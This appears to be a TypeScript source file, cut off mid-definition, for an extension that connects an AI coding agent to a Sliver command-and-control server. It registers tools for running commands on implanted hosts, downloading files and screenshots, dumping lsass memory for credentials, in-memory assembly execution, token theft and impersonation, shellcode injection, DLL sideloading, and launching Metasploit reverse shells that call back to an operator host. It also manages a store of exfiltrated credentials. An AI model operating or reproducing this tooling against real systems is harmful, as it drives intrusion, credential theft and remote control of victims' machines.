/**
 * pi-sliver — Sliver C2 operator client as a Pi extension.
 *
 * Exposes a Sliver server's gRPC operator API to the Pi coding agent as
 * native tools, plus live notifications when new sessions/beacons check in.
 * Uses `sliver-script` v2 (sliverarmory fork) under the hood — the same
 * operator `.cfg` you'd point `sliver-client` at.
 *
 * Configuration:
 *   PI_SLIVER_CONFIG        Path to an operator .cfg (overrides auto-discovery).
 *   PI_SLIVER_DISABLE       Any non-empty value disables the extension.
 *   PI_SLIVER_DOWNLOAD_DIR  Local dir for downloads/screenshots/built implants.
 *                           Default: $TMPDIR/pi-sliver.
 *
 * License: MIT
 */

import type { ExtensionAPI, ExtensionUIContext } from "@earendil-works/pi-coding-agent";
import { Type } from "typebox";
import { homedir, tmpdir } from "node:os";
import { basename, join } from "node:path";
import { mkdirSync, readFileSync, readdirSync, statSync, writeFileSync } from "node:fs";
import {
  ParseConfigFile,
  SliverClient,
  clientpb,
  commonpb,
  type SliverClientConfig,
  type InteractiveBeacon,
  type InteractiveSession,
} from "sliver-script";

// ---------------------------------------------------------------------------
// Config + connection state
// ---------------------------------------------------------------------------

const DISABLED = !!process.env.PI_SLIVER_DISABLE;
const CONFIG_OVERRIDE = process.env.PI_SLIVER_CONFIG?.trim();
const DOWNLOAD_DIR = process.env.PI_SLIVER_DOWNLOAD_DIR?.trim() || join(tmpdir(), "pi-sliver");

export function discoverConfigPath(): string | undefined {
  if (CONFIG_OVERRIDE) return CONFIG_OVERRIDE;
  const dir = join(homedir(), ".sliver-client", "configs");
  let entries: string[];
  try {
    entries = readdirSync(dir);
  } catch {
    return undefined;
  }
  const cfgs = entries.filter((f) => f.endsWith(".cfg")).map((f) => join(dir, f));
  if (cfgs.length === 0) return undefined;
  cfgs.sort((a, b) => statSync(b).mtimeMs - statSync(a).mtimeMs);
  return cfgs[0];
}

let client: SliverClient | undefined;
let clientConfig: SliverClientConfig | undefined;
let connectPromise: Promise<SliverClient> | undefined;
let configPath: string | undefined = discoverConfigPath();
let lastError: string | undefined;
let uiRef: ExtensionUIContext | undefined;
let eventSub: { unsubscribe: () => void } | undefined;

async function getClient(): Promise<SliverClient> {
  if (client && client.isConnected) return client;
  if (connectPromise) return connectPromise;
  if (!configPath) {
    throw new Error(
      "pi-sliver: no Sliver operator config found. Set PI_SLIVER_CONFIG or place a .cfg under ~/.sliver-client/configs/.",
    );
  }
  connectPromise = (async () => {
    try {
      const cfg = await ParseConfigFile(configPath!);
      const c = new SliverClient(cfg);
      await c.connect();
      client = c;
      clientConfig = cfg;
      lastError = undefined;
      subscribeEvents(c);
      return c;
    } catch (e: any) {
      lastError = e?.message ?? String(e);
      throw e;
    } finally {
      connectPromise = undefined;
    }
  })();
  return connectPromise;
}

function subscribeEvents(c: SliverClient) {
  try {
    eventSub?.unsubscribe();
  } catch {}
  // Error handler is mandatory: when the VM/tunnel drops, the gRPC stream
  // errors (code 14). Without this callback RxJS rethrows async and kills
  // the whole agent (uncaughtException). A dropped event stream is expected;
  // the next tool call reconnects via getClient().
  const sub = c.event$.subscribe({
    next: (event: any) => {
    if (!uiRef) return;
    const t: string = event?.EventType ?? "";
    try {
      if (t === "session-connected" && event.Session) {
        const s = event.Session;
        uiRef.notify(
          `[sliver] new session ${short(s.ID)} ${s.Name ?? ""} → ${s.Username ?? "?"}@${s.Hostname ?? "?"} (${s.OS}/${s.Arch}) from ${s.RemoteAddress ?? "?"}`,
          "info",
        );
      } else if (t === "session-disconnected" && event.Session) {
        uiRef.notify(`[sliver] session ${short(event.Session.ID)} disconnected`, "warning");
      } else if (t === "beacon-registered" && event.Beacon) {
        const b = event.Beacon;
        uiRef.notify(
          `[sliver] new beacon ${short(b.ID)} ${b.Name ?? ""} → ${b.Username ?? "?"}@${b.Hostname ?? "?"} (${b.OS}/${b.Arch})`,
          "info",
        );
      } else if (t === "job-started" && event.Job) {
        const j = event.Job;
        uiRef.notify(`[sliver] job #${j.ID} started: ${j.Name} (${j.Description})`, "info");
      } else if (t === "job-stopped" && event.Job) {
        uiRef.notify(`[sliver] job #${event.Job.ID} stopped`, "info");
      }
    } catch {}
    },
    error: () => {
      // Stream died (VM off, tunnel dropped). Stay quiet — reconnection is
      // handled lazily by the next tool call.
      eventSub = undefined;
    },
  });
  eventSub = sub as unknown as { unsubscribe: () => void };
}

export function short(id: unknown): string {
  return typeof id === "string" ? id.slice(0, 8) : String(id ?? "?");
}

// ---------------------------------------------------------------------------
// Tool helpers
// ---------------------------------------------------------------------------

type Content =
  | { type: "text"; text: string }
  | { type: "image"; data: string; mimeType: string };

type ToolResult = { content: Content[]; details: unknown };

// ts-proto returns `bytes` fields as Uint8Array, which JSON.stringify renders
// as {0: 1, 1: 2, ...}. Walk the object and base64 any byte payloads so the
// agent sees usable strings. Buffer is a Uint8Array subtype.
export function normalize(v: unknown): unknown {
  if (v == null) return v;
  if (v instanceof Uint8Array) return Buffer.from(v).toString("base64");
  if (Array.isArray(v)) return v.map(normalize);
  if (typeof v === "object") {
    const out: Record<string, unknown> = {};
    for (const [k, val] of Object.entries(v as object)) out[k] = normalize(val);
    return out;
  }
  return v;
}

function textResult(text: string, details: unknown = null): ToolResult {
  return { content: [{ type: "text", text }], details };
}
function jsonResult(obj: unknown): ToolResult {
  const plain = normalize(obj);
  return { content: [{ type: "text", text: JSON.stringify(plain, null, 2) }], details: plain };
}
function errorResult(e: unknown): ToolResult {
  const msg = e instanceof Error ? e.message : String(e);
  return { content: [{ type: "text", text: `error: ${msg}` }], details: { error: msg } };
}

type TargetParams = { target_type: "session" | "beacon"; target_id: string };

async function getTarget(p: TargetParams): Promise<InteractiveSession | InteractiveBeacon> {
  const c = await getClient();
  if (p.target_type === "beacon") return c.interactBeacon(p.target_id);
  return c.interactSession(p.target_id);
}

const TargetSchema = {
  target_type: Type.Union([Type.Literal("session"), Type.Literal("beacon")], {
    description: "Whether to address an interactive session or an asynchronous beacon",
  }),
  target_id: Type.String({ description: "Session UUID or Beacon UUID (see sliver_sessions / sliver_beacons)" }),
};

function ensureDownloadDir(): string {
  try {
    mkdirSync(DOWNLOAD_DIR, { recursive: true });
  } catch {}
  return DOWNLOAD_DIR;
}

function saveDownload(filename: string, data: Buffer): string {
  const path = join(ensureDownloadDir(), filename);
  writeFileSync(path, data);
  return path;
}

export function toBuffer(v: unknown): Buffer {
  if (!v) return Buffer.alloc(0);
  if (Buffer.isBuffer(v)) return v;
  if (v instanceof Uint8Array) return Buffer.from(v);
  if (typeof v === "string") return Buffer.from(v, "base64");
  return Buffer.alloc(0);
}

export function decodeBytes(v: unknown): string {
  if (!v) return "";
  if (v instanceof Uint8Array) return Buffer.from(v).toString("utf8");
  if (typeof v === "string") {
    // Already base64-encoded by `normalize()`? In raw responses we get
    // Uint8Array, but defensively handle base64 too.
    try {
      return Buffer.from(v, "base64").toString("utf8");
    } catch {
      return v;
    }
  }
  return "";
}

// Sliver ImplantConfig durations are int64 nanoseconds encoded as decimal
// strings in the modern proto. Older builds used numbers, which the new
// server quietly rejects with "record not found".
export function nsString(seconds: number): string {
  return String(Math.max(0, Math.floor(seconds)) * 1_000_000_000);
}

// Map a C2 URL scheme to the right Include* flag on ImplantConfig.
export function includeFlagsFor(c2Url: string): Record<string, boolean> {
  const scheme = c2Url.match(/^([a-z+]+):/i)?.[1]?.toLowerCase() ?? "";
  return {
    IncludeMTLS: scheme === "mtls",
    IncludeHTTP: scheme === "http" || scheme === "https",
    IncludeDNS: scheme === "dns",
    IncludeWG: scheme === "wg",
    IncludeNamePipe: scheme === "namedpipe",
    IncludeTCP: scheme === "tcppivot",
  };
}

// ---------------------------------------------------------------------------
// Extension factory
// ---------------------------------------------------------------------------

export default async function piSliverExtension(pi: ExtensionAPI) {
  if (DISABLED) return;

  pi.on("session_start", async (_event, ctx) => {
    if (ctx.hasUI) uiRef = ctx.ui;
    // Best-effort eager connect so events start flowing immediately.
    getClient().catch(() => {});
  });

  pi.on("session_shutdown", async () => {
    try {
      eventSub?.unsubscribe();
    } catch {}
    eventSub = undefined;
    try {
      await client?.disconnect();
    } catch {}
    client = undefined;
  });

  // ---- Discovery ----------------------------------------------------------

  pi.registerTool({
    name: "sliver_version",
    label: "Sliver: version",
    description: "Return the Sliver server version, git commit, and build info.",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        return jsonResult(await c.getVersion());
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_status",
    label: "Sliver: status",
    description:
      "One-shot snapshot of the Sliver server: which operator config is loaded, server version, connected operators, and counts of active sessions / beacons / jobs.",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        const [version, operators, sessions, beacons, jobs] = await Promise.all([
          c.getVersion().catch(() => undefined),
          c.operators().catch(() => []),
          c.sessions().catch(() => []),
          c.beacons().catch(() => []),
          c.jobs().catch(() => []),
        ]);
        return jsonResult({
          config_path: configPath,
          operator: clientConfig?.operator,
          server: clientConfig ? `${clientConfig.lhost}:${clientConfig.lport}` : undefined,
          version,
          operators: operators ?? [],
          counts: {
            sessions: (sessions ?? []).length,
            beacons: (beacons ?? []).length,
            jobs: (jobs ?? []).length,
          },
        });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_sessions",
    label: "Sliver: list sessions",
    description: "List all active Sliver implant sessions (interactive shells).",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        return jsonResult((await c.sessions()) ?? []);
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_beacons",
    label: "Sliver: list beacons",
    description: "List all known Sliver beacons (asynchronous, checkin-based implants).",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        return jsonResult((await c.beacons()) ?? []);
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_beacon_kill",
    label: "Sliver: kill beacon",
    description:
      "Remove (kill) a beacon by its UUID. The server-side beacon record is deleted; " +
      "if the implant checks in again it will re-register as a new beacon. " +
      "Use `sliver_beacons` to list beacon IDs first.",
    parameters: Type.Object({
      beacon_id: Type.String({ description: "Beacon UUID to remove (see sliver_beacons)" }),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        await c.rmBeacon(p.beacon_id);
        return jsonResult({ killed: true, beacon_id: p.beacon_id });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  // ---- Loot ---------------------------------------------------------------

  pi.registerTool({
    name: "sliver_loot_list",
    label: "Sliver: list loot",
    description:
      "List all loot items stored on the Sliver server. Loot is the built-in credential/file store " +
      "for exfiltrated data (creds, files, notes) collected during engagements.",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        const loot = (await c.lootAll()) ?? [];
        // Strip heavy File.Data from the listing; use sliver_loot_content to fetch it.
        return jsonResult(
          loot.map((l: any) => ({
            id: l.ID,
            name: l.Name,
            file_type: l.FileType,
            origin_host_uuid: l.OriginHostUUID,
            size: l.Size,
            has_content: !!l.File,
            filename: l.File?.Name,
          })),
        );
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_loot_add",
    label: "Sliver: add loot",
    description:
      "Store a loot item on the Sliver server. Provide either `local_path` (file contents uploaded from the operator box) " +
        "or `text` (inline string). `file_type` controls how the server treats the data.",
    parameters: Type.Object({
      name: Type.String({ description: "Human-readable loot name (e.g. 'helix /etc/shadow')" }),
      file_type: Type.Union([Type.Literal("text"), Type.Literal("binary")], {
        description: "text = UTF-8 string content, binary = raw bytes",
      }),
      local_path: Type.Optional(
        Type.String({ description: "Path to a local file whose bytes become the loot content" }),
      ),
      text: Type.Optional(
        Type.String({ description: "Inline text content (used if local_path is not set). For file_type=text." }),
      ),
      origin_host_uuid: Type.Optional(
        Type.String({ description: "Optional host UUID to attribute the loot to (see sliver_sessions/beacons)" }),
      ),
    }),
    async execute(_id, p) {
      try {
        if (!p.local_path && p.text === undefined) {
          throw new Error("sliver_loot_add: provide either local_path or text");
        }
        let data: Buffer;
        let filename: string;
        if (p.local_path) {
          data = readFileSync(p.local_path);
          filename = basename(p.local_path);
        } else {
          data = Buffer.from(p.text!, "utf8");
          filename = p.name;
        }
        const loot = {
          Name: p.name,
          FileType: p.file_type === "text" ? clientpb.FileType.TEXT : clientpb.FileType.BINARY,
          OriginHostUUID: p.origin_host_uuid ?? "",
          File: { Name: filename, Data: data } as commonpb.File,
        };
        const c = await getClient();
        return jsonResult(await c.lootAdd(loot as any));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_loot_content",
    label: "Sliver: loot content",
    description:
      "Fetch the stored content of a loot item by ID. For text loot returns the decoded UTF-8 string; " +
        "for binary loot returns base64 + saves a copy to the pi-sliver download dir.",
    parameters: Type.Object({
      loot_id: Type.String({ description: "Loot ID (see sliver_loot_list)" }),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        const res: any = await c.lootContent(p.loot_id);
        const loot = res?.Loot ?? res;
        const file = loot?.File;
        const ft: number = loot?.FileType;
        const buf = toBuffer(file?.Data);
        if (ft === clientpb.FileType.TEXT) {
          return jsonResult({ id: loot?.ID, name: loot?.Name, text: buf.toString("utf8"), size: buf.length });
        }
        // binary: save + return base64
        let saved: string | undefined;
        if (buf.length > 0) {
          saved = saveDownload(`loot-${loot?.ID ?? Date.now()}-${file?.Name ?? "bin"}`, buf);
        }
        return jsonResult({
          id: loot?.ID,
          name: loot?.Name,
          file_type: "binary",
          filename: file?.Name,
          size: buf.length,
          base64: buf.toString("base64"),
          local_path: saved,
        });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_loot_remove",
    label: "Sliver: remove loot",
    description: "Permanently delete a loot item from the Sliver server by ID.",
    parameters: Type.Object({
      loot_id: Type.String({ description: "Loot ID to remove (see sliver_loot_list)" }),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        await c.lootRemove(p.loot_id);
        return jsonResult({ removed: true, loot_id: p.loot_id });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_loot_update",
    label: "Sliver: update loot",
    description:
      "Update an existing loot item's metadata/content on the Sliver server. Like sliver_loot_add but " +
        "requires a loot ID and re-submits the full object.",
    parameters: Type.Object({
      loot_id: Type.String({ description: "Loot ID to update (see sliver_loot_list)" }),
      name: Type.Optional(Type.String({ description: "New human-readable name" })),
      file_type: Type.Optional(
        Type.Union([Type.Literal("text"), Type.Literal("binary")], { description: "text or binary" }),
      ),
      local_path: Type.Optional(Type.String({ description: "Path to local file with new content" })),
      text: Type.Optional(Type.String({ description: "New inline text content" })),
      origin_host_uuid: Type.Optional(Type.String({ description: "New host UUID to attribute to" })),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        // Fetch current to preserve unchanged fields
        const current: any = await c.lootContent(p.loot_id);
        const base = current?.Loot ?? current ?? {};
        let data: Buffer | undefined;
        let filename: string | undefined;
        if (p.local_path) {
          data = readFileSync(p.local_path);
          filename = basename(p.local_path);
        } else if (p.text !== undefined) {
          data = Buffer.from(p.text, "utf8");
          filename = p.name ?? base?.Name ?? "loot";
        }
        const loot = {
          ID: p.loot_id,
          Name: p.name ?? base?.Name ?? "",
          FileType:
            p.file_type === "text"
              ? clientpb.FileType.TEXT
              : p.file_type === "binary"
                ? clientpb.FileType.BINARY
                : (base?.FileType ?? clientpb.FileType.BINARY),
          OriginHostUUID: p.origin_host_uuid ?? base?.OriginHostUUID ?? "",
          File: data ? ({ Name: filename, Data: data } as commonpb.File) : base?.File,
        };
        return jsonResult(await c.lootUpdate(loot as any));
      } catch (e) {
        return errorResult(e);
      }
    },
  });


  pi.registerTool({
    name: "sliver_operators",
    label: "Sliver: operators",
    description: "List operators registered on the Sliver server and whether they are online.",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        return jsonResult((await c.operators()) ?? []);
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  // ---- Session / beacon interaction --------------------------------------

  pi.registerTool({
    name: "sliver_exec",
    label: "Sliver: execute",
    description:
      "Run a command on an implant (session or beacon). For sessions returns stdout, stderr, exit status, and PID. For beacons the call queues a task — the response contains the TaskID.",
    parameters: Type.Object({
      ...TargetSchema,
      exe: Type.String({ description: "Executable path on the implant (e.g. /usr/bin/whoami, C:\\Windows\\System32\\cmd.exe)" }),
      args: Type.Optional(Type.Array(Type.String(), { description: "Argument vector for the executable", default: [] })),
      output: Type.Optional(Type.Boolean({ description: "Whether to capture and return output. Defaults to true." })),
      timeout: Type.Optional(Type.Number({ description: "Implant-side timeout in seconds", minimum: 1, default: 60 })),
    }),
    async execute(_id, p) {
      try {
        const target = await getTarget(p);
        const res: any = await target.execute(p.exe, p.args ?? [], p.output ?? true, p.timeout);
        return jsonResult({
          status: res?.Status,
          pid: res?.Pid,
          stdout: decodeBytes(res?.Stdout),
          stderr: decodeBytes(res?.Stderr),
          response: res?.Response,
        });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_ls",
    label: "Sliver: ls",
    description: "List a directory on the implant.",
    parameters: Type.Object({
      ...TargetSchema,
      path: Type.Optional(Type.String({ description: "Remote path (defaults to current working dir)" })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.ls(p.path));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_pwd",
    label: "Sliver: pwd",
    description: "Return the implant's current working directory.",
    parameters: Type.Object({ ...TargetSchema }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.pwd());
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_cd",
    label: "Sliver: cd",
    description: "Change the implant's current working directory.",
    parameters: Type.Object({ ...TargetSchema, path: Type.String({ description: "Target directory" }) }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.cd(p.path));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_rm",
    label: "Sliver: rm",
    description: "Delete a file or directory on the implant.",
    parameters: Type.Object({
      ...TargetSchema,
      path: Type.String(),
      recursive: Type.Optional(Type.Boolean({ default: false })),
      force: Type.Optional(Type.Boolean({ default: false })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.rm(p.path, p.recursive, p.force));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_mkdir",
    label: "Sliver: mkdir",
    description: "Create a directory on the implant.",
    parameters: Type.Object({ ...TargetSchema, path: Type.String() }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.mkdir(p.path));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_cat",
    label: "Sliver: cat",
    description:
      "Read a small text file from the implant and return its contents inline. Truncates after `max_bytes`. For binary or large files use sliver_download instead.",
    parameters: Type.Object({
      ...TargetSchema,
      path: Type.String(),
      max_bytes: Type.Optional(Type.Number({ description: "Truncate after this many bytes (default 65536)", default: 65536 })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        // v2 download already gunzips and returns a Buffer.
        const buf = await t.download(p.path);
        const limit = p.max_bytes ?? 65536;
        const out = buf.subarray(0, limit).toString("utf8");
        return textResult(
          buf.length > limit
            ? `${out}\n\n[...truncated, ${buf.length - limit} more bytes — use sliver_download for the full file]`
            : out,
          { bytes: buf.length, truncated: buf.length > limit },
        );
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_download",
    label: "Sliver: download",
    description:
      "Download a file from the implant to the pi-sliver download dir on the operator box. Returns the local path and byte size.",
    parameters: Type.Object({
      ...TargetSchema,
      remote_path: Type.String(),
      local_name: Type.Optional(Type.String({ description: "Filename to save under (default: basename of remote_path)" })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const buf = await t.download(p.remote_path);
        const local = saveDownload(p.local_name ?? basename(p.remote_path), buf);
        return jsonResult({ local_path: local, bytes: buf.length });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_upload",
    label: "Sliver: upload",
    description: "Upload a local file from the operator box to a path on the implant.",
    parameters: Type.Object({
      ...TargetSchema,
      local_path: Type.String({ description: "Source file on the operator box" }),
      remote_path: Type.String({ description: "Destination path on the implant" }),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const data = readFileSync(p.local_path);
        return jsonResult(await t.upload(p.remote_path, data));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_ps",
    label: "Sliver: ps",
    description: "Process list on the implant.",
    parameters: Type.Object({
      ...TargetSchema,
      full_info: Type.Optional(Type.Boolean({ description: "Return extended per-process info", default: false })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.ps(p.full_info));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_netstat",
    label: "Sliver: netstat",
    description: "Active network connections on the implant.",
    parameters: Type.Object({ ...TargetSchema }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.netstat());
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_ifconfig",
    label: "Sliver: ifconfig",
    description: "Network interfaces and IP configuration on the implant.",
    parameters: Type.Object({ ...TargetSchema }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.ifconfig());
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_terminate",
    label: "Sliver: terminate process",
    description: "Kill a process on the implant by PID.",
    parameters: Type.Object({
      ...TargetSchema,
      pid: Type.Number(),
      force: Type.Optional(Type.Boolean({ default: false })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.terminate(p.pid, p.force));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_screenshot",
    label: "Sliver: screenshot",
    description:
      "Capture a screenshot from the implant host. Returns the image inline AND saves a PNG to the pi-sliver download dir.",
    parameters: Type.Object({ ...TargetSchema }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const shot: any = await t.screenshot();
        const buf = toBuffer(shot?.Data);
        const path = saveDownload(`screenshot-${Date.now()}.png`, buf);
        return {
          content: [
            { type: "image", data: buf.toString("base64"), mimeType: "image/png" },
            { type: "text", text: `saved to ${path} (${buf.length} bytes)` },
          ],
          details: { local_path: path, bytes: buf.length },
        };
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  // ---- Windows post-exploitation ------------------------------------------
  // These wrap the BaseCommands inherited by both InteractiveSession and
  // InteractiveBeacon, so they work on session OR beacon targets. Most are
  // Windows-only at the implant level (Sliver returns an error on Linux).

  pi.registerTool({
    name: "sliver_process_dump",
    label: "Sliver: process dump",
    description:
      "Dump a process's memory to a file on the implant. Classic use: dump lsass.exe (PID) for offline credential extraction with pypykatz/mimikatz. Windows.",
    parameters: Type.Object({
      ...TargetSchema,
      pid: Type.Number({ description: "PID of the process to dump (e.g. lsass.exe)" }),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const res: any = await t.processDump(p.pid);
        const buf = toBuffer(res?.Data);
        const path = saveDownload(`procdump-${p.pid}-${Date.now()}.dmp`, buf);
        return jsonResult({ local_path: path, bytes: buf.length, pid: p.pid });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_execute_assembly",
    label: "Sliver: execute-assembly",
    description:
      "Execute a .NET assembly in-memory inside a sacrificial process (AMSI/ETW bypass dependent on implant config). Uploads the assembly bytes from the operator box. Windows. Use for Rubeus, Seatbelt, SharpHound, etc.",
    parameters: Type.Object({
      ...TargetSchema,
      assembly_path: Type.String({ description: "Local path to the .NET assembly (.exe) on the operator box" }),
      args: Type.Optional(Type.Array(Type.String(), { description: "Arguments to pass to the assembly", default: [] })),
      process: Type.Optional(
        Type.String({ description: "Sacrificial process to host the assembly (default: notepad.exe or similar)", default: "" }),
      ),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const assembly = readFileSync(p.assembly_path);
        const res: any = await t.executeAssembly(assembly, p.args ?? [], p.process ?? "");
        return jsonResult({
          output: decodeBytes(res?.Response) || decodeBytes(res?.Output),
          response: res?.Response,
        });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_impersonate",
    label: "Sliver: impersonate",
    description:
      "Steal a token and impersonate the given user on the implant (Windows: LogonUser / DuplicateTokenEx). Subsequent commands run as that user until sliver_rev_to_self. Requires SeImpersonate or valid creds.",
    parameters: Type.Object({
      ...TargetSchema,
      username: Type.String({ description: "Target username to impersonate (DOMAIN\\user or user)" }),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.impersonate(p.username));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_rev_to_self",
    label: "Sliver: rev-to-self",
    description: "Revert the implant's token back to its original identity after sliver_impersonate. Windows.",
    parameters: Type.Object({ ...TargetSchema }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.revToSelf());
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_run_as",
    label: "Sliver: run-as",
    description: "Spawn a process as a different user (Windows CreateProcessWithLogonW). Use for credential-reuse checks when you have plaintext creds.",
    parameters: Type.Object({
      ...TargetSchema,
      username: Type.String({ description: "Username to run as (DOMAIN\\user or user)" }),
      process: Type.String({ description: "Executable to launch (e.g. C:\\Windows\\System32\\cmd.exe)" }),
      args: Type.String({ description: "Arguments as a single string" }),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(await t.runAs(p.username, p.process, p.args));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_inject_shellcode",
    label: "Sliver: inject shellcode (task)",
    description:
      "Inject raw shellcode into a process on the implant (self-inject if pid=0). Reads shellcode bytes from the operator box. Windows. Optional Sliver encoder name.",
    parameters: Type.Object({
      ...TargetSchema,
      shellcode_path: Type.String({ description: "Local path to raw shellcode (.bin) on the operator box" }),
      pid: Type.Optional(Type.Number({ description: "Target PID to inject into (0 = current/self)", default: 0 })),
      encoder: Type.Optional(Type.String({ description: "Sliver shellcode encoder name (default none)", default: "" })),
      rwx_pages: Type.Optional(Type.Boolean({ description: "Use RWX pages (default false)", default: false })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const shellcode = readFileSync(p.shellcode_path);
        const res: any = await t.task(p.pid ?? 0, shellcode, p.encoder ?? "", p.rwx_pages ?? false);
        return jsonResult({
          output: decodeBytes(res?.Response) || decodeBytes(res?.Output),
          response: res?.Response,
        });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_sideload",
    label: "Sliver: sideload DLL",
    description:
      "Reflectively load a DLL into a sacrificial process on the implant and call its exported entry point. Uploads the DLL from the operator box. Windows. Useful for BOFs/DLL tools.",
    parameters: Type.Object({
      ...TargetSchema,
      lib_path: Type.String({ description: "Local path to the .dll on the operator box" }),
      process_name: Type.String({ description: "Sacrificial process name (e.g. notepad.exe)" }),
      args: Type.Optional(Type.Array(Type.String(), { description: "Arguments to pass", default: [] })),
      entry_point: Type.Optional(
        Type.String({ description: "Exported function name to call (default: empty = DllMain)", default: "" }),
      ),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const data = readFileSync(p.lib_path);
        const res: any = await t.sideload(data, p.process_name, p.args ?? [], p.entry_point ?? "");
        return jsonResult({
          output: decodeBytes(res?.Response) || decodeBytes(res?.Output),
          response: res?.Response,
        });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_spawn_dll",
    label: "Sliver: spawn DLL",
    description:
      "Spawn a DLL as a new process (rather than loading into an existing one) and invoke its entry point. Uploads the DLL from the operator box. Windows.",
    parameters: Type.Object({
      ...TargetSchema,
      lib_path: Type.String({ description: "Local path to the .dll on the operator box" }),
      entry_point: Type.String({ description: "Exported function name to call" }),
      process_name: Type.String({ description: "Process name to spawn as" }),
      args: Type.Optional(Type.Array(Type.String(), { description: "Arguments to pass", default: [] })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        const data = readFileSync(p.lib_path);
        const res: any = await t.spawnDll(data, p.entry_point, p.process_name, p.args ?? []);
        return jsonResult({
          output: decodeBytes(res?.Response) || decodeBytes(res?.Output),
          response: res?.Response,
        });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_msf",
    label: "Sliver: msf (local)",
    description:
      "Generate and execute a Metasploit payload ON THE IMPLANT host, calling back to LHOST:LPORT. Bridges Sliver -> MSF for post-exploitation modules (hashdump, mimikatz). Windows/Linux.",
    parameters: Type.Object({
      ...TargetSchema,
      payload: Type.String({ description: "MSF payload string (e.g. windows/x64/meterpreter/reverse_tcp)" }),
      lhost: Type.String({ description: "Handler host the payload dials back to" }),
      lport: Type.Number({ description: "Handler port" }),
      encoder: Type.Optional(Type.String({ description: "MSF encoder (default none)", default: "" })),
      iterations: Type.Optional(Type.Number({ description: "Encoder iterations (0 = none)", default: 0 })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(
          await t.msf(p.payload, p.lhost, p.lport, p.encoder ?? "", p.iterations ?? 0),
        );
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
